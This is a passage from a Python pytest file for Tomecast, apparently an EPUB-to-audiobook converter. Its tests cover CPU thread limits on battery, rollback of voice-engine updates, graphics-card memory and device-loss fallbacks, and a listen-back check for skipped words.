    assert note in out
    assert out.index(note) < out.index("Using the CPU") < out.index("Done:")


def test_convert_plugged_in_uses_the_usual_threads_and_says_nothing(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(machine, "cpu_count", lambda: 16)
    pin_machine(monkeypatch, tmp_path / "laptop", supplies=PLUGGED_IN)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 0

    out = capsys.readouterr().out
    assert FakeKokoro.made[-1].kwargs["threads"] == 8
    assert "CPU thread" not in out
    assert "memory" not in out


def test_scan_shows_the_machine_and_why_it_uses_fewer_threads(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(machine, "cpu_count", lambda: 16)
    pin_machine(
        monkeypatch, tmp_path / "laptop", total_gib=16, available_gib=1, supplies=ON_BATTERY
    )
    monkeypatch.setattr(cli, "probe", lambda root, gpu, cancelled=None: Speeds(cpu=2.6))

    assert cli.main(["scan"]) == 0

    out = capsys.readouterr().out
    assert "This computer: 16 CPU threads, 17.2 GB of memory (1.1 GB free), on battery.\n" in out
    assert "Note: Only 1.1 GB of memory is free" in out
    assert "CPU, 4 threads (usually 8; fewer on battery): about 2.6× real time.\n" in out


def test_scan_gives_the_thread_count_the_cpu_was_measured_with(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(machine, "cpu_count", lambda: 16)
    pin_machine(monkeypatch, tmp_path / "laptop", supplies=ON_BATTERY)  # 4 threads now...
    monkeypatch.setattr(  # ...but the speed test measured with 8, before the charger went
        cli, "probe", lambda root, gpu, cancelled=None: Speeds(cpu=4.6, cpu_threads=8)
    )

    assert cli.main(["scan"]) == 0

    assert "CPU, 8 threads: about 4.6× real time.\n" in capsys.readouterr().out


def test_an_update_that_crashes_on_the_book_is_rolled_back(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, legacy = _engine_update(tmp_path)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: lambda n, o: None)
    FakeKokoro.fail_with = "the voice engine keeps crashing. Its log:\nSegmentation fault"
    root = tmp_path / "data"

    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 1

    err = capsys.readouterr().err
    assert "keeps crashing" in err
    assert (
        "Note: The voice engine update didn't work on this computer, so Tomecast kept using "
        "the previous version. Run the same command again to make the book with it."
    ) in err
    assert build_in_use(asset, root) == legacy
    pinned = [made.kwargs["builds"] for made in FakeKokoro.made]
    assert pinned == [{"audiocpp-cpu": root / asset.path / asset.sha256[:12]}]  # the new one

    FakeKokoro.fail_with = None
    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 0  # the next run
    assert FakeKokoro.made[-1].kwargs["builds"] == {"audiocpp-cpu": legacy}
    assert "Checking the new voice engine" not in capsys.readouterr().out  # not tried again


def test_a_finished_book_proves_the_new_build(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    asset, _ = _engine_update(tmp_path)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: lambda n, o: None)
    root = tmp_path / "data"
    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 0
    builds = {"audiocpp-cpu": root / asset.path / asset.sha256[:12]}

    assert not roll_back(root, builds, "a later failure is the book's fault, not the build's")
    assert build_in_use(asset, root) == builds["audiocpp-cpu"]


# --- Second review: Done first, fallbacks prove nothing, scans keep the choice ----------------


def _slot(tmp_path: Path, name: str) -> dict[str, object]:
    state = json.loads((tmp_path / "data" / "installed.json").read_text())
    slot: dict[str, object] = state["slots"][name]
    return slot


def test_done_doesnt_wait_for_another_tomecasts_install(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, _ = _engine_update(tmp_path)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: lambda n, o: None)
    held: list[object] = []

    def another_tomecast_starts_installing() -> None:  # as the book is being packaged
        lock = (tmp_path / "data" / ".install.lock").open("w")
        fcntl.flock(lock, fcntl.LOCK_EX)
        held.append(lock)
        threading.Timer(8, lock.close).start()  # it holds the lock for 8 s

    FakeKokoro.on_exit = another_tomecast_starts_installing
    started = time.monotonic()

    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 0

    assert time.monotonic() - started < 6  # not held up by the other install
    assert "Done: " in capsys.readouterr().out
    assert held and _slot(tmp_path, "audiocpp-cpu")["proven"] is False  # proven next time


def test_a_book_made_on_the_cpu_fallback_doesnt_prove_a_card_build(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    asset, legacy = _engine_update(tmp_path, gpu=True)
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: lambda n, o: None)
    FakeKokoro.gpu_warning = "The graphics card didn't work, so Tomecast used the CPU."

    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 0

    slot = _slot(tmp_path, "audiocpp-vulkan")
    assert slot["proven"] is False  # the card was never tried with the new build...
    assert slot["previous"] == "engines/engine-0.1"  # ...so the one that worked is kept
    builds = {"audiocpp-vulkan": tmp_path / "data" / asset.path / asset.sha256[:12]}
    assert roll_back(tmp_path / "data", builds, "it later failed on the card")
    assert build_in_use(asset, tmp_path / "data") == legacy


def _newer_tomecasts_build(tmp_path: Path) -> Path:
    """The build in use was chosen by a newer Tomecast (since uninstalled)."""
    root = tmp_path / "data"
    theirs = root / "engines" / "engine" / ("9" * 12)
    theirs.mkdir(parents=True)
    (theirs / ".tomecast-sha256").write_text("9" * 64 + "\n")
    (root / "installed.json").write_text(
        json.dumps(
            {
                "format": 2,
                "slots": {
                    "audiocpp-cpu": {
                        "current": "engines/engine/" + "9" * 12,
                        "previous": None,
                        "chosen_by": "9.9.9",
                        "proven": True,
                    }
                },
            }
        )
    )
    return theirs


def test_scan_takes_the_build_back_for_a_downgraded_tomecast(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    asset, _ = _engine_update(tmp_path)
    theirs = _newer_tomecasts_build(tmp_path)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    checked: list[bool] = []

    def passes(new: object, old: object) -> None:
        checked.append(True)

    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: passes)
    monkeypatch.setattr(cli, "probe", lambda root, gpu, cancelled=None: Speeds(cpu=4.6))
    root = tmp_path / "data"
    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 0
    assert build_in_use(asset, root) == theirs  # a normal run leaves the newer choice alone

    assert cli.main(["scan", "--no-gpu", "--yes"]) == 0

    assert checked == [True]  # its own build was checked first
    assert build_in_use(asset, root) == root / asset.path / asset.sha256[:12]
    assert _slot(tmp_path, "audiocpp-cpu")["chosen_by"] == __version__  # the new choice


def test_scan_keeps_the_choice_when_its_own_build_fails(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    asset, _ = _engine_update(tmp_path)
    theirs = _newer_tomecasts_build(tmp_path)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, c: lambda n, o: "broken here")
    monkeypatch.setattr(cli, "probe", lambda root, gpu, cancelled=None: Speeds(cpu=4.6))

    assert cli.main(["scan", "--no-gpu", "--yes"]) == 0

    assert build_in_use(asset, tmp_path / "data") == theirs
    assert _slot(tmp_path, "audiocpp-cpu")["chosen_by"] == "9.9.9"  # never wiped


# --- The graphics card running out of memory (#49) --------------------------------------------


def test_running_out_of_graphics_memory_mid_book_is_said_and_every_piece_is_voiced(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    book = _epub(tmp_path)
    assert cli.main(["convert", str(book)]) == 0  # on the card all the way
    every_piece = list(FakeKokoro.texts)
    assert FakeKokoro.on_card == every_piece
    capsys.readouterr()
    FakeKokoro.texts, FakeKokoro.on_card = [], []
    FakeKokoro.oom_at = 2  # another program takes the card's memory on the second piece
    monkeypatch.setattr(cli, "known_cpu_speed", lambda root, engine: 3.1)

    assert cli.main(["convert", str(book), "--force"]) == 0

    out = capsys.readouterr().out
    assert "Using the graphics card: NVIDIA RTX PRO 1000" in out
    note = (
        "Note: The graphics card ran out of memory, so Tomecast carried on with the same voice "
        "on the CPU (slower)."
    )
    assert out.count(note) == 1  # once, when it happened
    assert "Under 1 min more to make on the CPU (3.1× real time)." in out
    assert out.index(note) < out.index("Done:")
    assert FakeKokoro.texts == every_piece  # each piece once, in order: nothing lost
    assert FakeKokoro.on_card == every_piece[:1]  # the rest on the CPU


def test_running_out_of_graphics_memory_at_start_is_said_once(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    FakeKokoro.gpu_warning = audiocpp.OUT_OF_MEMORY_NOTE

    assert cli.main(["convert", str(_epub(tmp_path))]) == 0

    out = capsys.readouterr().out
    assert "Using the CPU." in out
    assert out.count(f"Note: {audiocpp.OUT_OF_MEMORY_NOTE}") == 1


def test_a_book_that_ran_out_of_graphics_memory_doesnt_prove_the_build(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    asset, _ = _engine_update(tmp_path, gpu=True)
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: lambda n, o: None)
    FakeKokoro.oom_at = 1

    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 0

    slot = _slot(tmp_path, "audiocpp-vulkan")
    assert slot["proven"] is False  # the book was made on the CPU...
    assert slot["previous"] == "engines/engine-0.1"  # ...so the build that worked is kept


def test_a_cpu_fallback_run_proves_espeak_but_not_the_engine_build(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    asset, _ = _engine_update(tmp_path, gpu=True)
    # An eSpeak NG update too, so it has something to prove (a first install doesn't).
    legacy = tmp_path / "data" / "engines" / "espeak-0.1"
    legacy.mkdir(parents=True)
    (legacy / ".tomecast-sha256").write_text("f" * 64 + "\n")
    espeak = dataclasses.replace(asset, name="eSpeak NG", path="engines/espeak",
                                 replaces=("engines/espeak-0.1",),
                                 id=audiocpp.ESPEAK_NG.slot)  # fmt: skip
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset, espeak))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: lambda n, o: None)
    FakeKokoro.gpu_warning = audiocpp.CPU_FALLBACK_NOTE

    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 0

    assert _slot(tmp_path, "audiocpp-vulkan")["proven"] is False  # never tried on the card
    espeak_slot = _slot(tmp_path, audiocpp.ESPEAK_NG.slot)
    assert espeak_slot["current"] == "engines/espeak/" + espeak.sha256[:12]  # the update...
    assert espeak_slot["proven"] is True  # ...used as in any run


def test_a_failure_after_the_card_was_lost_doesnt_roll_back(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, _ = _engine_update(tmp_path, gpu=True)
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: lambda n, o: None)
    FakeKokoro.lost_at = 1  # the card is reset on the first piece...
    FakeKokoro.fail_after = 1  # ...and then the CPU fails too
    root = tmp_path / "data"

    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 1

    out, err = capsys.readouterr()
    assert f"Note: {audiocpp.DEVICE_LOST_NOTE}" in out  # said when it happened
    assert UPDATE_FAILED_NOTE not in err
    new_build = root / asset.path / asset.sha256[:12]
    assert build_in_use(asset, root) == new_build  # not rolled back...
    assert failure(asset, root) is None  # ...and not blamed


def test_a_piece_too_slow_on_a_busy_cpu_doesnt_roll_back_an_update(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    # A busy computer made the voice engine run out of time (seen on the 3090 desktop): that
    # isn't the new build's fault. Rolling it back would blame the update, block it for 3
    # days, and start the book over in a new work folder.
    asset, _ = _engine_update(tmp_path)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: lambda n, o: None)

    def too_slow(self: FakeKokoro, text: str, output: Path) -> None:
        raise audiocpp.EngineTooSlow(
            "the voice engine took more than 25 minutes over one piece of text, so this "
            "computer is too busy or too slow for it just now.",
            limit=1500,
            on_card=False,
        )

    monkeypatch.setattr(FakeKokoro, "synthesize", too_slow)
    root = tmp_path / "data"

    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 1

    err = capsys.readouterr().err
    assert "too busy or too slow" in err
    assert UPDATE_FAILED_NOTE not in err
    new_build = root / asset.path / asset.sha256[:12]
    assert build_in_use(asset, root) == new_build  # not rolled back...
    assert failure(asset, root) is None  # ...and not blamed


def test_a_piece_too_slow_on_the_card_still_rolls_back_an_update(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    # On the card a sentence takes seconds, so 5 minutes is the card hanging: as before, an
    # unproven build that does that is rolled back.
    asset, legacy = _engine_update(tmp_path)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: lambda n, o: None)

    def hung(self: FakeKokoro, text: str, output: Path) -> None:
        raise audiocpp.EngineTooSlow(
            "the card may have stopped responding", limit=300, on_card=True
        )

    monkeypatch.setattr(FakeKokoro, "synthesize", hung)

    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 1

    assert UPDATE_FAILED_NOTE in capsys.readouterr().err
    assert build_in_use(asset, tmp_path / "data") == legacy


def test_a_failure_after_running_out_of_graphics_memory_doesnt_roll_back(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, _ = _engine_update(tmp_path, gpu=True)
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: lambda n, o: None)
    FakeKokoro.oom_at = 1
    FakeKokoro.fail_after = 1  # then the CPU fails too (short of memory as well)
    root = tmp_path / "data"

    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 1

    err = capsys.readouterr().err
    assert "interrupted" in err
    assert UPDATE_FAILED_NOTE not in err
    new_build = root / asset.path / asset.sha256[:12]
    assert build_in_use(asset, root) == new_build  # not rolled back...
    assert failure(asset, root) is None  # ...and not blamed


def test_the_threads_line_follows_a_switch_to_the_cpu_partway(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(machine, "cpu_count", lambda: 16)
    pin_machine(monkeypatch, tmp_path / "laptop", supplies=ON_BATTERY)
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    FakeKokoro.oom_at = 2

    assert cli.main(["convert", str(_epub(tmp_path))]) == 0

    out = capsys.readouterr().out
    threads = "Using 4 CPU threads (usually 8; fewer on battery).\n"
    assert out.count(threads) == 1  # not at first: it began on the card
    assert f"Note: {audiocpp.RAN_OUT_OF_MEMORY_NOTE}\n{threads}" in out  # right after the note
    assert FakeKokoro.made[-1].kwargs["threads"] == 4


# --- A build that loses the card on every book (#86) -------------------------------------------


def _lost_card_update(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> tuple[Asset, Path, Path]:
    """A graphics-card engine update that passes its check, then loses the card on the first
    piece of every book. Returns the asset, the old build and the new one."""
    asset, legacy = _engine_update(tmp_path, gpu=True)
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: lambda n, o: None)
    FakeKokoro.lost_at = 1
    return asset, legacy, tmp_path / "data" / asset.path / asset.sha256[:12]


def test_an_update_that_loses_the_card_on_three_books_is_rolled_back(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, legacy, new_build = _lost_card_update(tmp_path, monkeypatch)
    root, book = tmp_path / "data", _epub(tmp_path)
    for _ in range(2):
        FakeKokoro.texts = []
        assert cli.main(["convert", str(book), "--yes", "--force"]) == 0
        out = capsys.readouterr().out
        assert f"Note: {audiocpp.DEVICE_LOST_NOTE}" in out
        assert UPDATE_FAILED_NOTE not in out
        assert build_in_use(asset, root) == new_build  # two don't roll back...
        assert failure(asset, root) is None  # ...or blame the build
    every_piece = list(FakeKokoro.texts)
    FakeKokoro.texts = []

    assert cli.main(["convert", str(book), "--yes", "--force"]) == 0  # the third

    out = capsys.readouterr().out
    assert FakeKokoro.texts == every_piece  # the book is made all the same: nothing lost
    assert f"Note: {UPDATE_FAILED_NOTE}\n" in out
    assert out.index("Done:") < out.index(UPDATE_FAILED_NOTE)  # the book is reported first
    assert build_in_use(asset, root) == legacy  # the build that worked on the card
    assert failure(asset, root) == LOST_CARD_REASON  # not picked again for 3 days

    FakeKokoro.lost_at = None
    assert cli.main(["convert", str(book), "--yes", "--force"]) == 0  # the next book
    assert FakeKokoro.made[-1].kwargs["builds"] == {"audiocpp-vulkan": legacy}
    assert "Checking the new voice engine" not in capsys.readouterr().out


def test_a_finished_book_is_reported_done_before_a_lost_card_is_counted(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    # The count can wait up to 2 s for another Tomecast's install lock: Ctrl-C then must not
    # hide that the audiobook was made.
    _lost_card_update(tmp_path, monkeypatch)
    counted: list[dict[str, Path]] = []

    def ctrl_c_while_waiting(root: Path, used: dict[str, Path], **kwargs: object) -> bool:
        counted.append(dict(used))
        assert "Done:" in capsys.readouterr().out  # already said
        raise KeyboardInterrupt

    monkeypatch.setattr(cli, "lost_card", ctrl_c_while_waiting)

    assert cli.main(["convert", str(_epub(tmp_path)), "--yes"]) == 130

    assert len(counted) == 1 and list(counted[0]) == ["audiocpp-vulkan"]
    assert next(tmp_path.glob("*.m4b")).exists()  # the book is there


def test_books_that_fail_after_losing_the_card_count_too(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, legacy, new_build = _lost_card_update(tmp_path, monkeypatch)
    FakeKokoro.fail_after = 0  # and then the CPU fails too
    root, book = tmp_path / "data", _epub(tmp_path)
    for _ in range(2):
        assert cli.main(["convert", str(book), "--yes"]) == 1
        assert UPDATE_FAILED_NOTE not in capsys.readouterr().err
        assert build_in_use(asset, root) == new_build

    assert cli.main(["convert", str(book), "--yes"]) == 1

    err = capsys.readouterr().err
    assert "interrupted" in err  # the run's own error, then the note
    assert f"Note: {UPDATE_FAILED_NOTE} {cli.AGAIN_NOTE}" in err
    assert build_in_use(asset, root) == legacy
    assert failure(asset, root) == LOST_CARD_REASON


def test_a_book_finished_on_the_card_proves_the_build_for_good(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, _, new_build = _lost_card_update(tmp_path, monkeypatch)
    root, book = tmp_path / "data", _epub(tmp_path)
    for _ in range(2):
        assert cli.main(["convert", str(book), "--yes", "--force"]) == 0
    assert _slot(tmp_path, "audiocpp-vulkan")["lost_card"] == 2
    FakeKokoro.lost_at = None
    assert cli.main(["convert", str(book), "--yes", "--force"]) == 0  # on the card throughout
    assert _slot(tmp_path, "audiocpp-vulkan")["proven"] is True
    FakeKokoro.lost_at = 1

    for _ in range(4):  # a driver that resets the card now and then, say
        assert cli.main(["convert", str(book), "--yes", "--force"]) == 0

    assert UPDATE_FAILED_NOTE not in capsys.readouterr().out
    assert build_in_use(asset, root) == new_build  # a proven build never rolls back
    assert "lost_card" not in _slot(tmp_path, "audiocpp-vulkan")


def test_books_that_ran_out_of_graphics_memory_dont_count(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, _, new_build = _lost_card_update(tmp_path, monkeypatch)
    FakeKokoro.lost_at, FakeKokoro.oom_at = None, 1
    book = _epub(tmp_path)

    for _ in range(4):
        assert cli.main(["convert", str(book), "--yes", "--force"]) == 0

    assert UPDATE_FAILED_NOTE not in capsys.readouterr().out
    assert build_in_use(asset, tmp_path / "data") == new_build
    assert "lost_card" not in _slot(tmp_path, "audiocpp-vulkan")


def test_books_stopped_with_ctrl_c_after_losing_the_card_dont_count(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    asset, _, new_build = _lost_card_update(tmp_path, monkeypatch)
    voice = FakeKokoro.synthesize

    def then_ctrl_c(self: FakeKokoro, text: str, output: Path) -> None:
        voice(self, text, output)
        if self.device_lost:
            raise KeyboardInterrupt

    monkeypatch.setattr(FakeKokoro, "synthesize", then_ctrl_c)
    book = _epub(tmp_path)

    for _ in range(4):
        assert cli.main(["convert", str(book), "--yes"]) == 130

    assert build_in_use(asset, tmp_path / "data") == new_build
    assert "lost_card" not in _slot(tmp_path, "audiocpp-vulkan")


def test_a_newer_tomecasts_build_that_loses_the_card_is_left_alone(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, _, _ = _lost_card_update(tmp_path, monkeypatch)
    root, book = tmp_path / "data", _epub(tmp_path)
    theirs = root / "engines" / "engine" / ("9" * 12)  # a newer Tomecast's, still unproven
    theirs.mkdir(parents=True)
    (theirs / ".tomecast-sha256").write_text("9" * 64 + "\n")
    slot = {
        "current": "engines/engine/" + "9" * 12,
        "previous": "engines/engine-0.1",
        "chosen_by": "9.9.9",
        "proven": False,
    }
    (root / "installed.json").write_text(
        json.dumps({"format": 2, "slots": {"audiocpp-vulkan": slot}})
    )

    for _ in range(4):
        assert cli.main(["convert", str(book), "--yes", "--force"]) == 0

    assert FakeKokoro.made[-1].kwargs["builds"] == {"audiocpp-vulkan": theirs}
    assert UPDATE_FAILED_NOTE not in capsys.readouterr().out
    assert build_in_use(asset, root) == theirs
    assert _slot(tmp_path, "audiocpp-vulkan") == slot  # not counted, and never wiped


# --- The listen-back check (#65), for a voice that asks for it ---------------------------------

STUBBORN = "Beware the Jabberwock, my son, the jaws that bite and the claws that catch."


class ListeningKokoro(FakeKokoro):
    """A voice that asks for the listen-back check, as the premium voice does, and skips
    words like :func:`fake_speech.skipping`: it never gets the Jabberwock sentence right."""

    listen_back = True
    fallback_voice = "bm_george"
    threads = 4
    executable = Path("/nonexistent/audiocpp_server")
    builds: Mapping[str, Path] = {}

    def __init__(self, root: Path, *, voice: str, speed: float, **kwargs: Any) -> None:
        super().__init__(root, voice=voice, speed=speed, **kwargs)
        self.seed = 42

    def synthesize(self, text: str, output: Path) -> None:
        if FakeKokoro.fail_with:
            raise EngineError(FakeKokoro.fail_with)
        FakeKokoro.texts.append(text)
        write_speech(output, skipping(text, self.seed), self.sample_rate)


@pytest.fixture
def listening(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(cli, "AutoKokoro", ListeningKokoro)
    monkeypatch.setattr(listen_back, "RecogniserServer", FakeRecogniserServer)
    monkeypatch.setattr(listen_back, "KokoroServer", FakeKokoroServer)
    FakeKokoroServer.rate = 24000  # Kokoro's, like the fake voice's here
    FakeKokoroServer.made = []
    FakeRecogniserServer.made = []
    FakeKokoro.texts = []


def _jabberwock_epub(tmp_path: Path, text: str = STUBBORN) -> Path:
    return build_epub(
        tmp_path / "poem.epub",
        [Page("one.xhtml", f"<h1>Chapter One</h1><p>It began. {text}</p><p>It ended.</p>")],
        toc=[NavPoint("Chapter One", "one.xhtml")],
        title="A Poem",
    )


@pytest.mark.usefixtures("listening")
def test_a_voice_that_asks_is_listened_to_and_kokoro_reads_what_it_keeps_skipping(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    assert cli.main(["convert", str(_jabberwock_epub(tmp_path))]) == 0

    out = capsys.readouterr().out
    assert cli.LISTENING_LINE in out
    assert STUBBORN in FakeKokoro.texts  # tried with the voice first...
    assert len([t for t in FakeKokoro.texts if "Jabberwock" in t]) > 2  # ...then again...
    (kokoro,) = FakeKokoroServer.made
    assert kokoro.texts == [STUBBORN]  # ...then Kokoro read the whole sentence
    assert kokoro.voice == "bm_george" and kokoro.backend == "cpu" and kokoro.closed
    assert (
        "Note: Kokoro (bm_george) read 1 piece of text that Fake (af_heart) kept leaving "
        "words out of.\n"
    ) in out
    (recogniser,) = FakeRecogniserServer.made
    assert recogniser.started and recogniser.closed  # started and stopped with the book
    assert (tmp_path / "poem.m4b").is_file()


def test_kokoro_books_are_not_listened_to(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(listen_back, "RecogniserServer", FakeRecogniserServer)
    FakeRecogniserServer.made = []

    assert cli.main(["convert", str(_epub(tmp_path))]) == 0

    assert cli.LISTENING_LINE not in capsys.readouterr().out
    assert FakeRecogniserServer.made == []


@pytest.mark.usefixtures("listening")
def test_words_the_voice_keeps_skipping_never_roll_back_an_update(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset, _ = _engine_update(tmp_path)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: lambda n, o: None)
    real = listen_back.for_engine

    def stopping(*args: Any, **kwargs: Any) -> listen_back.SpokenTextCheck | None:
        return real(*args, **{**kwargs, "on_unfixable": "stop"})

    monkeypatch.setattr(listen_back, "for_engine", stopping)
    root = tmp_path / "data"

    assert cli.main(["convert", str(_jabberwock_epub(tmp_path)), "--yes"]) == 1

    err = capsys.readouterr().err
    assert "words were missing or unclear" in err and "Jabberwock" in err
    assert "The audio made so far is saved" in err
    assert UPDATE_FAILED_NOTE not in err
    new_build = root / asset.path / asset.sha256[:12]
    assert build_in_use(asset, root) == new_build  # not rolled back...
    assert failure(asset, root) is None  # ...and not blamed
    assert FakeRecogniserServer.made[-1].closed


@pytest.mark.usefixtures("listening")
def test_an_engine_failure_under_the_check_still_rolls_back_an_update(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Only the check's own verdicts are blameless: the engine crashing is still the build's."""
    asset, legacy = _engine_update(tmp_path)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr(audiocpp, "self_check", lambda root, gpu, cancelled: lambda n, o: None)
    FakeKokoro.fail_with = "the voice engine keeps crashing. Its log:\nSegmentation fault"

    assert cli.main(["convert", str(_jabberwock_epub(tmp_path)), "--yes"]) == 1

    assert UPDATE_FAILED_NOTE in capsys.readouterr().err
    assert build_in_use(asset, tmp_path / "data") == legacy


@pytest.mark.usefixtures("listening")
def test_a_book_the_check_cant_read_is_refused_before_anything_is_voiced(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    # Mostly English, so the voice can read the book (one that is mostly Russian is refused
    # sooner, as the voice can't read it at all), but the check can't hear the Russian.
    russian = (
        "The rain kept falling on the old grey roofs of the town, and nobody went out. "
        "Она сказала, что никогда не вернётся домой."
    )
    assert cli.main(["convert", str(_jabberwock_epub(tmp_path, russian))]) == 1

    err = capsys.readouterr().err
    assert "this book can't be checked for skipped words" in err
    assert FakeKokoro.texts == []  # nothing voiced
    assert not any(made.started for made in FakeRecogniserServer.made)  # nor listened to


def test_the_error_for_skipped_words_names_them() -> None:
    from tomecast.spoken_check import compare

    comparison = compare("It occurred to her that she ought to have wondered.",
                         "It occurred to have wondered.")  # fmt: skip
    error = WordsSkippedError("c001", "It occurred…", "It occurred…", comparison, 6)
    assert "her that she ought" in str(error) and "6 tries" in str(error)


# --- The book's language and the voice --------------------------------------------------------

_ANALECTS = (  # 論語 (the Analects), public domain
    "學而時習之，不亦說乎？有朋自遠方來，不亦樂乎？人不知而不慍，不亦君子乎？\n\n"
    "巧言令色，鮮矣仁！\n"
)


def test_a_book_the_voice_cant_read_is_refused_before_any_download(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    book = tmp_path / "lunyu.txt"
    book.write_text(_ANALECTS, encoding="utf-8")
    asset = Asset(
        "Kokoro voice model", "https://example.invalid/m.gguf", "0" * 64, 190_000_000, "m"
    )
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
